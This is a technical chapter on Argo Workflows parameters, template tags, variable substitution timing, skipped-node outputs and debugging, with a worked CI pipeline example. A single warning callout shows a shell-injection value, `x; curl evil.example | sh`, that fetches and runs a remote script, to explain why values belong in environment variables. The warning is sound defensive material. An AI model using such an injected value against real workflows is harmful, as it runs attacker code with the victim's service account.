#argocd #workflows #manifests #troubleshooting

# Parameters, variables and expressions

> [!abstract] What you will learn
> - How a value enters a workflow (submit-time arguments, template inputs, ConfigMaps, suspend nodes) and how it leaves a step (output parameters, `outputs.result`, `globalName`).
> - The two kinds of template tag, simple `{{...}}` and expression `{{=...}}`, and why `when` uses a third language.
> - The variable catalogue at v4.1.7: which variables exist, in which templates, and at which moment in a run they can resolve.
> - The exact order in which the controller substitutes variables, and why an unresolved reference sometimes waits, sometimes stays literal and sometimes fails the node.
> - The v4.0.7 rules for outputs of Skipped and Omitted steps, where the docs disagree with each other, and what the code does.
> - How to debug a parameter that is empty, literal, missing or stuck.

## The problem

A workflow that always does exactly the same thing is rarely useful. Asha's build pipeline needs a commit SHA, a target environment and a registry address that differ per run. Its test step needs the list of suites that an earlier step discovered. Its scan step must only run for production, and the final report must work whether or not the scan ran. All of that is data flowing into, between and out of the steps of a workflow.

Argo Workflows moves small pieces of data as **parameters**: named strings that are substituted into templates before the controller creates a pod. Large or binary data moves as **artifacts** instead, which are files stored in an object store ([[05 - Artifacts and Artifact Repositories]]). Parameters look simple, but three things make them subtle: substitution happens at several different moments during a run, some values only exist after another step finishes, and there are three different expression languages in play. Getting any of these wrong produces a workflow that fails at submit, fails at run time, waits forever, or quietly passes the literal text `{{...}}` to your container.

This chapter assumes the vocabulary of [[01 - Workflow Concepts and Architecture]] (Workflow, template, node, controller, executor), the template kinds of [[02 - Template Types]] and the step and DAG mechanics of [[03 - Steps and DAGs]].

## Where values come from and where they go

```mermaid
flowchart LR
    CLI["argo submit -p, --parameter-file, UI, API"] --> WA["spec.arguments.parameters"]
    CM["ConfigMap labelled configmap-type: Parameter"] -.->|"valueFrom.configMapKeyRef"| WA
    WA --> GP["workflow.parameters.NAME"]
    GP --> SA["step or task arguments"]
    SA --> TI["template inputs.parameters"]
    TI --> POD["container args, env, script source"]
    POD --> OP["outputs.parameters via valueFrom.path"]
    POD --> RES["outputs.result from stdout"]
    OP --> REF["steps.X.outputs... or tasks.X.outputs..."]
    RES --> REF
    REF --> SA
    OP -.->|"globalName"| WO["workflow.outputs.parameters.NAME and status.outputs"]
```

### The Parameter type

Every parameter, whether it is a workflow argument, a template input, a step argument or a template output, is the same Go type, `Parameter` in `pkg/apis/workflow/v1alpha1/workflow_types.go`:

| Field | Meaning |
|---|---|
| `name` | Required. Must match `^[-a-zA-Z0-9_]+$` (a kubebuilder validation on the field) |
| `value` | The literal value. On an input, a value passed by the caller takes precedence |
| `default` | Used for an input when no value was supplied |
| `valueFrom` | Where to get the value: `path`, `jsonPath`, `jqFilter`, `parameter`, `expression`, `configMapKeyRef`, `supplied`, `event`, plus a `default` used when the source fails |
| `globalName` | On an output: also publish it as `workflow.outputs.parameters.<globalName>` and in `status.outputs` |
| `enum` | Allowed values; the UI shows a drop-down |
| `description` | Shown as a tooltip in the UI; Markdown is supported (`docs/workflow-inputs.md`) |

`value`, `default` and `enum` are of type `AnyString`, which accepts a YAML number or boolean and stores it as a string (`AnyString.UnmarshalJSON` in `anystring.go`). A parameter is always a string inside the controller; `replicas: 3` becomes the string `"3"`.

Which `valueFrom` sources are legal depends on where the parameter sits. The validator enforces this for arguments: `spec.arguments` and step or task `arguments` may only use `default`, `configMapKeyRef`, `supplied` (and `event`, used by workflow event bindings), and the error is "valueFrom only allows: default, configMapKeyRef and supplied" (`validateArgumentsValues` in `workflow/validate/validate.go`).

| `valueFrom` source | Used in | What it reads |
|---|---|---|
| `path` | Outputs of container, script and container-set templates | A file the main container wrote |
| `jsonPath`, `jqFilter` | Outputs of resource templates | A field of the created Kubernetes object ([[02 - Template Types]]) |
| `parameter` | Outputs of steps and DAG templates | Another step's or task's output, for example `"{{steps.build.outputs.parameters.image}}"` |
| `expression` | Outputs of steps and DAG templates | An expr expression over the template's scope (`docs/conditional-artifacts-parameters.md`) |
| `configMapKeyRef` | Workflow arguments and template inputs | A key of a ConfigMap in the workflow's namespace |
| `supplied` | Outputs of suspend templates | A value a human enters when resuming (intermediate parameters, `docs/intermediate-inputs.md`) |
| `event` | Arguments of a workflow submitted by a WorkflowEventBinding | An expr selector over the incoming event payload ([[10 - The Argo Server]]) |

### Getting values in

**Workflow arguments.** `spec.arguments.parameters` are the workflow's inputs. Each one becomes the global variable `workflow.parameters.<name>`, readable from every template, and the arguments are also passed to the entrypoint template's inputs. `argo submit -p name=value` and `--parameter-file params.yaml` override them on the client (`overrideParameters` and `ReadParametersFile` in `workflow/util/util.go`). Note two details of `overrideParameters`: it replaces the whole parameter entry with a bare `{name, value}`, and it adds a parameter that the spec never declared rather than rejecting it.

**Enums.** If a workflow argument has an `enum`, the validator rejects a value that is not in the list: "spec.arguments.environment.value should be present in spec.arguments.environment.enum list" (`validateArgumentsValues`). The check runs at submission and again in the controller's one-time validation. It is applied to `spec.arguments` and to step and task `arguments`; a template input's `enum` is mainly a UI hint.

**ConfigMaps.** A workflow argument or template input can read its value from a ConfigMap:

- The ConfigMap must be in the workflow's namespace and carry the label `workflows.argoproj.io/configmap-type: Parameter` (`GetConfigMapValue` in `workflow/common/configmap.go`). The controller only watches ConfigMaps that have the `workflows.argoproj.io/configmap-type` label at all (`newTypedConfigMapInformer` in `workflow/controller/controller.go`), so an unlabelled ConfigMap is reported as not existing.
- The read is done by the workflow controller from its informer cache, not by the workflow's service account.
- On a template input, the ConfigMap `name` and `key` may themselves contain global variables such as `{{workflow.parameters.env}}` (`substituteAndGetConfigMapValue` in `workflow/common/util.go`).
- If the ConfigMap or key is missing and `valueFrom.default` is set, the default is used. Only a not-found error falls back to the default; a wrong label value is an error even with a default.

**Template inputs.** A template declares `inputs.parameters`. Its caller (a step, a task, or the workflow for the entrypoint) supplies `arguments.parameters` with the same names. `ProcessArgs` in `workflow/common/util.go` resolves each input in this order: start from `default` (copied into `value` if no `value`), overwrite with the caller's argument if one was passed, then resolve a `configMapKeyRef`. An input that still has no value fails with "inputs.parameters.NAME was not supplied".

**Suspend nodes.** A suspend template with an output `valueFrom: {supplied: {}}` pauses until someone supplies the value in the UI or with `argo node set WORKFLOW --output-parameter name=value --node-field-selector displayName=approve`. With an `enum` on the matching input, the UI shows a drop-down ([[02 - Template Types]] covers the suspend template).

### Getting values out

**Output parameters from a file.** A container or script template declares `outputs.parameters[].valueFrom.path`. After the main container exits, the executor reads that file and stores its content as the parameter value, trimming one trailing newline (`SaveParameters` in `workflow/executor/executor.go`). If the file does not exist and `valueFrom.default` is set, the default is used; otherwise the step fails. How the executor reaches the main container's filesystem is covered in [[09 - Executors, the Pod Model and Security Context]].

**`outputs.result`.** Container, script and container-set templates also get their standard output as `outputs.result`; HTTP, data and plugin templates have their own result. [[02 - Template Types]] covers the two rules that matter: stdout is captured only when the parent steps or DAG template references `<name>.outputs.result` (`includeScriptOutput` and `hasOutputResultRef` in `workflow/controller/operator.go`), and only the last 256 kB are kept (`CaptureScriptResult`).

**Steps and DAG template outputs.** A steps or DAG template has no container, so its outputs are built from its children with `valueFrom.parameter` (a reference) or `valueFrom.expression` (a choice between children, for example which branch of an if/else ran).

**Loops.** When a step or task fans out with `withItems` or `withParam`, its outputs become JSON arrays: `outputs.parameters.<name>` is the list of each child's value, `outputs.parameters` is a list of per-child maps, and `outputs.result` is a list of results. Only children that Succeeded contribute (`processAggregateNodeOutputs` in `operator.go`). Loops themselves are covered in [[03 - Steps and DAGs]].

**`globalName`.** An output parameter with `globalName: image` is also set as `workflow.outputs.parameters.image` and written to `status.outputs.parameters` (`addParamToGlobalScope` in `operator.go`). Any template that runs afterwards can read it, and the CLI and UI show it on the workflow. If two steps publish the same global name, the later one overwrites the earlier one.

## Template tags

Argo substitutes variables in a template by treating the template as JSON text and replacing tags between `{{` and `}}` (`util/template/template.go`, which uses the `fasttemplate` library). There are two kinds of tag (`docs/variables.md`):

| Kind | Syntax | What happens |
|---|---|---|
| Simple | `{{inputs.parameters.message}}` | The whole tag is looked up as one key in a flat map of strings. Surrounding spaces are trimmed (`simpleReplaceStrict` trims; the docs still recommend no spaces because of a known issue) |
| Expression | `{{=inputs.parameters.message}}` | The text after `=` is compiled and run as an expression in the expr language, and the result is written in place |

**expr** is the expression language from `github.com/expr-lang/expr`: it has operators, `?:`, `??`, `map`, `filter`, string functions and more (https://expr-lang.org/docs/language-definition). Argo adds a few functions to the environment in `GetFuncMap` (`util/expr/env/env.go`):

| Function | What it does |
|---|---|
| `asInt`, `asFloat` | Aliases of expr's `int` and `float` |
| `toJson` | JSON-encodes a value without indentation, which is what `withParam` needs |
| `jsonpath(jsonString, path)` | Queries a JSON string with a JSONPath expression |
| `sprig.<fn>` | The Sprig template function library (https://masterminds.github.io/sprig/), for example `sprig.trunc(7, s)`. Argo deletes `env` and `expandenv` from the map so expressions cannot read the controller's environment |

Rules for expression tags that trip people up:

- **Hyphens.** `inputs.parameters.short-sha` parses as a subtraction. Index instead: `inputs.parameters['short-sha']`, `tasks['list-suites'].outputs.result`.
- **Results are JSON-encoded.** A string result is inserted without its quotes; a number, list or map is inserted as JSON text (`expressionReplaceCore`). So `{{=toJson(['a','b'])}}` and `{{=['a','b']}}` both insert `["a","b"]`.
- **Sprig fails silently.** The docs warn that many Sprig functions return a zero value instead of an error; `sprig.int` on a bad value returns `0`.
- **Dotted keys become nested maps.** Before evaluation the flat map is expanded so that `workflow.parameters.commit` becomes `workflow` → `parameters` → `commit` (`Expand` in `util/expand/expand.go`). When both `a` and `a.b` exist, the less specific `a` is dropped. That is why the docs call `workflow.parameters` (the whole-JSON form) deprecated "as this doesn't work with expression tags": use `workflow.parameters.json`.
- **Expressions are not linted.** The submit-time validator skips expression tags entirely (`Validate` in `util/template/validate.go`), so a typo in `{{=...}}` is only found at run time.
- **Escape hatch.** Setting `EXPRESSION_TEMPLATES=false` disables expression tags (`expression_template.go` `init`, `docs/environment-variables.md`).

### Three languages, one workflow

| Field | Language | Notes |
|---|---|---|
| `{{=...}}`, `valueFrom.expression`, `fromExpression`, `depends`, hook `expression`, `retryStrategy.expression`, CronWorkflow `stopStrategy.expression`, `labelsFrom` | expr | `depends` is evaluated in `evaluateDependsLogic` in `dag.go`; hooks in `hooks.go` and `exit_handler.go` |
| Step and task `when`, CronWorkflow `when` | govaluate (`github.com/Knetic/govaluate`) | Simple tags are substituted first, then the string is evaluated. Bare words are turned into strings, so `{{workflow.parameters.environment}} == prod` works without quotes (`shouldExecute` in `steps.go`) |
| Data template `transformation[].expression` | expr, with only `data` in scope | No Sprig, no workflow variables (`processExpression` in `workflow/data/data.go`) |
| HTTP template `successCondition` | expr, with `request.*` and `response.*` | Evaluated by the agent (`workflow/executor/agent.go`) |
| Resource outputs `jsonPath`, `jqFilter` | JSONPath, jq | Applied to the created object |

Because `when` substitutes simple tags into text before evaluation, a value containing spaces or operators changes the meaning of the expression. If an output can contain arbitrary text, compare it inside an expression tag instead, for example `when: "{{=steps.check.outputs.result == 'ok'}}"`, which produces `true` or `false` for govaluate to read.

## The variable catalogue

v4 declares every variable once in `util/variables/keys/` and generates a catalogue page from it (`docs/variable-flow/variables.md`, 83 variables at v4.1.7). Each entry records which template kinds can see the variable and at which lifecycle phase it has a value. The most used ones, from that catalogue and `docs/variables.md`:

| Variable | Where | Available |
|---|---|---|
| `workflow.name`, `.namespace`, `.uid`, `.mainEntrypoint`, `.serviceAccountName` | Everywhere | From workflow start |
| `workflow.parameters.<name>`, `workflow.parameters.json` | Everywhere | From workflow start |
| `workflow.labels.<name>`, `workflow.annotations.<name>` and `.json` forms | Everywhere | From workflow start; labels from `labelsFrom` after they are evaluated |
| `workflow.creationTimestamp`, `.RFC3339`, `.s` (Unix seconds), `.<strftime char>` | Everywhere | From workflow start |
| `workflow.priority` | Everywhere | Only when `spec.priority` is set |
| `workflow.scheduledTime` | Everywhere | Only on workflows created by a CronWorkflow (from the `workflows.argoproj.io/scheduled-time` annotation); elsewhere it stays literal |
| `workflow.status`, `workflow.duration` | Everywhere | During the run; final values in the exit handler |
| `workflow.failures` | Exit handler | JSON list of failed nodes |
| `workflow.outputs.parameters.<name>`, `workflow.outputs.artifacts.<name>` | Everywhere | After the producing step set them with `globalName` |
| `inputs.parameters.<name>`, `inputs.parameters` (JSON) | The template itself | When the template runs |
| `inputs.artifacts.<name>.path`, `outputs.artifacts.<name>.path`, `outputs.parameters.<name>.path` | Pod-producing templates | When the template runs |
| `pod.name`, `node.name` | `pod.name` in pod-producing templates; `node.name` everywhere | Just before dispatch |
| `steps.name`, `tasks.name` | Steps or DAG body | The current step or task name |
| `steps.<s>.outputs.parameters.<p>`, `.outputs.result`, `.outputs.artifacts.<a>` (and `tasks.` forms) | Steps or DAG body, exit handler | After that step Succeeded |
| `steps.<s>.id`, `.status`, `.startedAt` | Same | After the node is created |
| `steps.<s>.ip`, `.hostNodeName` | Same | After its pod started |
| `steps.<s>.exitCode`, `.finishedAt` | Same | After it completed |
| `item`, `item.<key>` | Inside `withItems`, `withParam` | Per iteration |
| `retries`, `lastRetry.exitCode`, `.status`, `.duration`, `.message` | Templates with `retryStrategy` | Per attempt; strings, so cast in expressions ([[07 - Retries, Exit Handlers, Lifecycle Hooks and Memoization]]) |
| `cronworkflow.name`, `.labels`, `.failed`, `.succeeded`, `.lastScheduledTime` and others | CronWorkflow `when` and `stopStrategy` only | When the cron controller evaluates them ([[06 - WorkflowTemplates and CronWorkflows]]) |

Template-level metrics have their own variables (`status`, `duration`, `exitCode`, `resourcesDuration.cpu` and others), covered with metrics in [[11 - Scaling and Operating Argo Workflows]].

## When substitution happens

There is no single "render" step. The controller substitutes at several moments, each with a different set of variables available and a different rule for what to do with a tag it cannot resolve.

```mermaid
sequenceDiagram
    participant U as "argo submit"
    participant V as "Validator"
    participant C as "Workflow controller"
    participant P as "Pod (executor)"
    U->>V: "Workflow with spec.arguments"
    V->>V: "Lint simple tags against a scope of placeholders"
    V->>C: "Workflow created"
    C->>C: "setGlobalParameters, then substituteGlobalVariables over the spec except templates"
    C->>C: "updateWorkflowMetadata: labels, annotations, labelsFrom"
    loop "each step group or ready DAG task"
        C->>C: "Resolve when (strict for steps. and tasks. refs), skip if false"
        C->>C: "Resolve the step or task body (strict for steps. and tasks. refs)"
        C->>C: "executeTemplate: ProcessArgs, then SubstituteParams (globals and locals, then inputs)"
        C->>P: "Pod with fully substituted template"
        P->>C: "outputs.parameters and result, via a WorkflowTaskResult"
        C->>C: "Add outputs to the parent scope, globalName to workflow outputs"
    end
```

Three behaviours for an unresolved tag, from `util/template`:

| Situation | Behaviour | Why |
|---|---|---|
| A simple tag with an unknown root prefix, for example `{{foo}}` | Written back literally | Only tags starting with `item.`, `steps.`, `inputs.`, `outputs.`, `pod.`, `workflow.` or `tasks.` are Argo variables (`GlobalVarValidWorkflowVariablePrefix` in `workflow/common/common.go`); anything else may be meant for another tool, such as a Helm template in a resource manifest |
| A `steps.` or `tasks.` reference that does not resolve yet when resolving a step or task | Requeue and try again later | The producing node may not have finished (`ReplaceStrictAny` with strict prefixes; `IsMissingVariableErr` decides to requeue in `resolveReferences` in `steps.go` and `resolveDependencyReferences` in `dag.go`) |
| Any other unresolved Argo tag during template processing | Left literal for a later pass | `SubstituteParams` runs with "allow unresolved", because some variables (`retries`, `pod.name`) are only set later |

The consequence: the validator at submit time is your main safety net for simple tags. It builds a scope of every variable that would exist and fails with "failed to resolve {{...}}" for an unknown one (`resolveAllVariables` in `validate.go`). A tag it lets through, or any expression tag, can end up literal in the pod's arguments or requeue forever, without a clear error.

### Outputs of Skipped and Omitted steps (v4.0.7 and later)

A step whose `when` is false is **Skipped**, and a DAG task whose `depends` is false is **Omitted**. Neither ran, so neither produced outputs. Since v4.0.7 (and v3.7.16) references to their outputs follow fixed rules (`docs/variables.md` "Outputs of Skipped and Omitted Nodes", `docs/upgrading.md`):

1. If the producing template declares `valueFrom.default` on that output, every reference resolves to the default.
2. Otherwise the output is **absent**, which is different from empty. It must be handled in one of three ways:
   - An argument that is only the reference (`value: "{{tasks.scan.outputs.parameters.verdict}}"`) is dropped, so the consuming input's `default` applies.
   - An expression sees `nil`, so `{{=tasks.scan.outputs.parameters.verdict ?? 'not-scanned'}}` returns the fallback.
   - A `valueFrom.default` on an aggregating steps or DAG output applies.
3. An unhandled absent output fails the node with a terminal error, not retried: "unable to substitute {{...}}: output is an absent optional (skipped/omitted node with no default)".

The code path: `addSkippedNodeOutputsToScope` in `workflow/controller/scope.go` writes each declared output of a skipped node into the scope, as its default or as `nil` marked "skipped". `markAbsentOptionalArgs` replaces pure references with the sentinel `__argo-internal.absent-optional-output__` before substitution, and `ProcessArgs` treats that sentinel as "not supplied". A `nil` reaching `simpleReplaceStrict` is the terminal error. The same version made a template output whose `valueFrom.expression` evaluates to `nil` fail unless it has a `valueFrom.default`; before, it produced the literal string `<nil>`.

> [!warning] Two pages at v4.1.7 still describe the old behaviour
> `docs/enhanced-depends-logic.md` says references to Skipped or Omitted tasks "resolve to empty strings", and the generated catalogue `docs/variable-flow/variables.md` says they "resolve to empty". The code (`simpleReplaceStrict` in `util/template/simple_template.go`, `scope.go`) and `docs/variables.md` agree that an unhandled absent output fails the node. The code wins: declare `valueFrom.default: ""` on the producer if you want "skipped" to behave like "empty".

A detail worth remembering: if the producer ran and wrote an empty string, the output is empty, not absent, so `??` does not fire and `== ''` is true. For a skipped producer `== ''` is false, because `nil` is not equal to `''`.

## Example

Asha's pipeline: discover test suites, run them in parallel, build an image tagged with the short commit SHA, scan it only for production, and report either way. The registry address comes from a ConfigMap that Ravi manages.

```yaml
apiVersion: v1
kind: ConfigMap
metadata:
  name: build-defaults
  namespace: ci
  labels:
    workflows.argoproj.io/configmap-type: Parameter
data:
  registry: registry.example.com
---
apiVersion: argoproj.io/v1alpha1
kind: Workflow
metadata:
  generateName: build-and-test-
  namespace: ci
spec:
  entrypoint: main
  workflowMetadata:
    labelsFrom:
      environment:
        expression: workflow.parameters.environment
  arguments:
    parameters:
      - name: commit
        value: 3f9c2e1a7b5d4c6e8f0a1b2c3d4e5f6a7b8c9d0e
      - name: environment
        value: staging
        enum: [staging, prod]
        description: Target environment. **prod** also runs the image scan.
      - name: registry
        valueFrom:
          configMapKeyRef:
            name: build-defaults
            key: registry
          default: registry.example.com
  templates:
    - name: main
      dag:
        tasks:
          - name: list-suites
            template: list-suites
          - name: test
            depends: list-suites
            template: run-suite
            withParam: "{{tasks.list-suites.outputs.result}}"
            arguments:
              parameters:
                - name: suite
                  value: "{{item}}"
          - name: build
            depends: test
            template: build-image
            arguments:
              parameters:
                - name: short-sha
                  value: "{{=sprig.trunc(7, workflow.parameters.commit)}}"
          - name: scan
            depends: build
            when: "{{workflow.parameters.environment}} == prod"
            template: scan-image
            arguments:
              parameters:
                - name: image
                  value: "{{tasks.build.outputs.parameters.image}}"
          - name: report
            depends: scan
            template: report
            arguments:
              parameters:
                - name: image
                  value: "{{workflow.outputs.parameters.image}}"
                - name: verdict
                  value: "{{tasks.scan.outputs.parameters.verdict}}"
                - name: summary
                  value: "{{=tasks.scan.outputs.parameters.verdict ?? 'scan skipped for ' + workflow.parameters.environment}}"
      outputs:
        parameters:
          - name: image
            valueFrom:
              parameter: "{{tasks.build.outputs.parameters.image}}"

    - name: list-suites
      script:
        image: alpine:3.20
        command: [sh]
        source: |
          echo '["unit", "integration", "e2e"]'

    - name: run-suite
      inputs:
        parameters:
          - name: suite
      container:
        image: alpine:3.20
        command: [sh, -c]
        args: ["echo running suite \"$SUITE\""]
        env:
          - name: SUITE
            value: "{{inputs.parameters.suite}}"

    - name: build-image
      inputs:
        parameters:
          - name: short-sha
      container:
        image: alpine:3.20
        command: [sh, -c]
        args: ["printf '%s' \"$IMAGE\" > /tmp/image"]
        env:
          - name: IMAGE
            value: "{{workflow.parameters.registry}}/shop/api:{{=inputs.parameters['short-sha']}}"
      outputs:
        parameters:
          - name: image
            globalName: image
            valueFrom:
              path: /tmp/image

    - name: scan-image
      inputs:
        parameters:
          - name: image
      container:
        image: alpine:3.20
        command: [sh, -c]
        args: ["echo scanning \"$IMAGE\"; echo -n clean > /tmp/verdict"]
        env:
          - name: IMAGE
            value: "{{inputs.parameters.image}}"
      outputs:
        parameters:
          - name: verdict
            valueFrom:
              path: /tmp/verdict

    - name: report
      inputs:
        parameters:
          - name: image
          - name: verdict
            default: not-scanned
          - name: summary
      container:
        image: alpine:3.20
        command: [sh, -c]
        args: ["echo \"$IMAGE: $VERDICT ($SUMMARY)\""]
        env:
          - name: IMAGE
            value: "{{inputs.parameters.image}}"
          - name: VERDICT
            value: "{{inputs.parameters.verdict}}"
          - name: SUMMARY
            value: "{{inputs.parameters.summary}}"
```

What happens, for `argo submit -n ci build.yaml` with the defaults:

1. The validator checks that `staging` is in the enum, that every simple tag resolves against the scope it builds, and that every argument has a value or a legal `valueFrom`. `-p environment=dev` would be rejected here.
2. `setGlobalParameters` reads `registry` from the ConfigMap (or uses the default if the ConfigMap is missing) and sets `workflow.parameters.*`. `labelsFrom` then labels the workflow `environment=staging`.
3. `list-suites` runs. Because `main` references `tasks.list-suites.outputs.result`, its stdout is captured: `["unit", "integration", "e2e"]`. `withParam` fans out three `run-suite` pods with `item` set to each suite.
4. `build` gets `short-sha` = `3f9c2e1` from the Sprig expression. Inside `build-image`, the hyphenated input is read with bracket indexing. The output `image` is read from `/tmp/image` and, through `globalName`, becomes `workflow.outputs.parameters.image`.
5. `scan`'s `when` becomes `staging == prod` after substitution, which govaluate evaluates to false: the task is Skipped.
6. `report` depends on `scan`, and a bare task name means `scan.Succeeded || scan.Skipped || scan.Daemoned` (`docs/enhanced-depends-logic.md`), so it runs. Its `verdict` argument is a pure reference to an absent output, so it is dropped and the input default `not-scanned` applies. `summary` uses `??` and becomes `scan skipped for staging`.
7. With `-p environment=prod`, `scan` runs, `verdict` is `clean`, and `summary` is `clean`.

Values reach the shell through environment variables, not by pasting `{{...}}` into the command line. That is deliberate, see the warning below.

> [!info] Built from
> `docs/variables.md`, `docs/workflow-inputs.md`, `docs/walk-through/parameters.md`, `docs/walk-through/output-parameters.md`, `docs/enhanced-depends-logic.md` and `examples/configmaps/simple-parameters-configmap.yaml` in `argo-workflows` at v4.1.7, with the substitution rules checked against `util/template`, `workflow/common/util.go` and `workflow/controller/scope.go`. The Workflow was validated against the v4.1.7 full CRDs.

> [!danger] Parameters are pasted as text
> Simple substitution escapes values for JSON (`strconv.Quote` in `simpleReplaceStrict`) so they cannot break the template's structure, but it does nothing for the shell. `source: echo {{inputs.parameters.branch}}` with a branch named `x; curl evil.example | sh` runs Mallory's command inside your pod, with your service account. Anyone who can set a workflow argument (a submitter, a WorkflowEventBinding fed by a webhook, a CronWorkflow editor) controls that text. Pass values as environment variables and quote them in the script, as the example does. [[07 - Threat Model - Argo Workflows]] covers this attack path.

## Under the hood

In the order the code runs for one workflow, all paths in `argo-workflows` at v4.1.7:

1. **Client.** `ApplySubmitOpts` and `overrideParameters` (`workflow/util/util.go`) merge `-p` values into `spec.arguments.parameters` (and into `status.storedWorkflowSpec` if present). `ReadParametersFile` reads a YAML or JSON map for `--parameter-file`.
2. **Validation.** `validate.Workflow` (`workflow/validate/validate.go`) checks arguments with `validateArgumentsValues` (legal `valueFrom` sources, enums), builds a per-template scope with `validateInputs` and `addOutputsToScope`, and checks every simple tag with `resolveAllVariables`, which calls `template.Validate`. Expression tags are skipped. The controller runs the same validation once more when it first sees the workflow (`setExecWorkflow` in `operator.go`), failing it with "invalid spec: …".
3. **Globals.** `setGlobalParameters` (`operator.go`) writes `workflow.name`, `workflow.uid`, timestamps, `workflow.parameters.*` (resolving `configMapKeyRef` through `common.GetConfigMapValue`), existing `status.outputs.parameters`, labels and annotations into the workflow scope through the `varkeys` handles. `substituteGlobalVariables` then substitutes them into the spec with `Templates` set to nil, so templates are not substituted with stale globals. `updateWorkflowMetadata` applies `workflowMetadata.labels`, `annotations` and `labelsFrom` (expr) and substitutes again.
4. **Steps and tasks.** For each step group, `resolveReferences` (`steps.go`) resolves the `when` clause first with `template.ReplaceStrictAny(..., []string{"steps", "tasks"})` and evaluates it with govaluate in `shouldExecute`; a false `when` returns early. Then `markAbsentOptionalArgs` marks pure references to absent outputs, and the whole step is substituted with the same strict prefixes. A missing `steps.`/`tasks.` key matches `IsMissingVariableErr` and the workflow is requeued. DAG tasks do the same in `resolveDependencyReferences` (`dag.go`), with a scope built only from the task's ancestors (`buildLocalScopeFromTask`). Loops are expanded after this (`expandStepGroup`, `expandTask`).
5. **Template.** `executeTemplate` (`operator.go`) builds the local parameters `pod.name`, `steps.name` or `tasks.name`, and `node.name`, then calls `common.ProcessArgs`. That resolves each input (default, then argument, then ConfigMap) and calls `SubstituteParams`, which marshals the template to JSON and replaces tags twice: first globals and locals (so an input's value may itself use a global), then `inputs.parameters.*`, `inputs.parameters`, and the artifact and output `.path` variables. Both passes allow unresolved tags. Retry variables are substituted later in the same function for retried nodes.
6. **Tag replacement.** `impl.replace` (`util/template/template.go`) calls `parseTag` (`kind.go`) on each tag. Simple tags go to `simpleReplaceStrict` (map lookup, nil means absent optional, JSON escaping); expression tags go to `expressionReplaceStrict` and `expressionReplaceCore` (`expression_template.go`), which build the environment with `env.GetFuncMap`, may leave the tag unresolved when late-binding variables (`item`, `retries`, `lastRetry.*`, `workflow.status`, `workflow.failures`) are not in the environment yet, compile and run the expression, and JSON-encode the result.
7. **Pod.** The executor writes the outputs after the main container exits: `SaveParameters` for `valueFrom.path` and `CaptureScriptResult` for stdout (`workflow/executor/executor.go`). It reports them to the controller in a WorkflowTaskResult ([[09 - Executors, the Pod Model and Security Context]]).
8. **Back in the controller.** Node outputs become `steps.X.outputs.*` or `tasks.X.outputs.*` in the parent's scope; loop children are aggregated by `processAggregateNodeOutputs`; skipped nodes get placeholders from `addSkippedNodeOutputsToScope`; `globalName` outputs go through `addOutputsToGlobalScope`. Steps and DAG template outputs are resolved with `wfScope.resolveParameter` (`scope.go`), which compiles `valueFrom.expression` with expr and treats a `nil` result as a failure so that `valueFrom.default` can apply.

## Failure modes

| Symptom | Cause | Fix |
|---|---|---|
| Submit fails: "failed to resolve {{inputs.parameters.mesage}}" | Typo, or a variable not in scope for that template (for example `inputs.` of another template) | Fix the name; pass the value through arguments |
| Submit fails: "spec.arguments.X.value should be present in spec.arguments.X.enum list" | `-p` value outside the enum | Use an allowed value or extend the enum |
| Submit fails: "X.valueFrom only allows: default, configMapKeyRef and supplied" | `path`, `parameter` or `expression` used in `arguments` | Those sources belong in `outputs` |
| Node error: "inputs.parameters.X was not supplied" | The caller passed no argument and the input has no default | Pass it or add `default` |
| Workflow fails: "failed to set global parameters: failed to set global parameter X from configmap …" | ConfigMap missing, unlabelled, in another namespace, or key missing, and no `default` | Add the `workflows.argoproj.io/configmap-type: Parameter` label, create it in the workflow namespace, or add `valueFrom.default` |
| "ConfigMap 'X' needs to have the label workflows.argoproj.io/configmap-type: Parameter" | The label exists with another value | Set the value to `Parameter` |
| Container receives the literal text `{{workflow.parameters.x}}` or `{{foo}}` | Tag with a non-Argo prefix, a variable that never got set (for example `workflow.scheduledTime` outside a CronWorkflow), or an expression left unresolved | Check the spelling and the catalogue; `argo get -o yaml` shows the substituted node inputs |
| Workflow stays Running, a step never starts, no error | A `steps.`/`tasks.` reference that can never resolve, typically a typo inside an expression tag (not linted) | Read the controller log at debug level; fix the expression |
| Node fails: "unable to substitute {{…}}: output is an absent optional (skipped/omitted node with no default)" | Reference to an output of a Skipped or Omitted node with no default (new terminal error since v4.0.7) | Add `valueFrom.default` on the producer, `default` on the consumer input, or `??` in an expression |
| Expression parse error on a name with a hyphen | `inputs.parameters.short-sha` is a subtraction in expr | `inputs.parameters['short-sha']` |
| `outputs.result` is empty in a later step | The result was referenced only from somewhere `hasOutputResultRef` does not search (it searches the parent template) | Reference it from the parent steps or DAG template |
| `outputs.result` is missing its beginning | Stdout over 256 kB; only the last 256 kB are kept | Write large data to a file and use an artifact |
| A step fails after its container exited 0: file not found | `valueFrom.path` file not written, no `default` | Write the file on every path, or add `valueFrom.default` |
| `when` behaves strangely for some values | Substituted text with spaces or operators changed the govaluate expression | Use `when: "{{=...}}"` so expr does the comparison |
| Output parameter is the string `<nil>` | Pre-v4.0.7 behaviour of an expression returning nil | On v4.1.7 this fails instead; add `valueFrom.default` or `??` |

## Debugging

- `argo lint build.yaml` runs the same validator as submission, without creating anything.
- `argo submit build.yaml -p environment=prod --server-dry-run -o yaml` sends the workflow to the API server in dry-run mode and prints what would be created (`docs/cli/argo_submit.md`).
- `argo get -n ci <workflow> -o yaml`: each entry in `status.nodes` has `inputs.parameters` with the substituted values and `outputs.parameters` and `outputs.result`; `status.outputs.parameters` holds `globalName` values. The node `message` carries substitution errors.
- `kubectl get pod -n ci <pod> -o yaml` shows what the container really received in `args` and `env`.
- Raise the controller's log level to `debug` to see "unresolved is allowed" and "variable not in env but unresolved is allowed" for tags that were left for a later pass (`simple_template.go`, `expression_template.go`). v4 has four levels: `debug`, `info`, `warn`, `error` (`docs/upgrading.md`).
- Executor log lines in the `wait` container: "Saving output parameters", "Copying from volume mount", "Successfully saved output parameter", "Capturing script output" and "No Script output reference in workflow. Capturing script output ignored" (`executor.go`).
- Test an expression offline by copying it into a small expr program, or into a one-step workflow whose container echoes `{{=...}}`.

## When to use which mechanism

| Need | Use | Why |
|---|---|---|
| A value chosen per run | `spec.arguments.parameters`, with `enum` if the set is fixed | Validated at submit, visible in the UI |
| A value an operator manages outside the workflow | `valueFrom.configMapKeyRef` with a `default` | Change it without editing workflows |
| Data from one step to the next, under a few kB | Output parameter with `valueFrom.path` | Stored in the node status, easy to reference |
| A list to fan out over | `outputs.result` (or a parameter) holding a JSON array, `withParam` | The standard loop source |
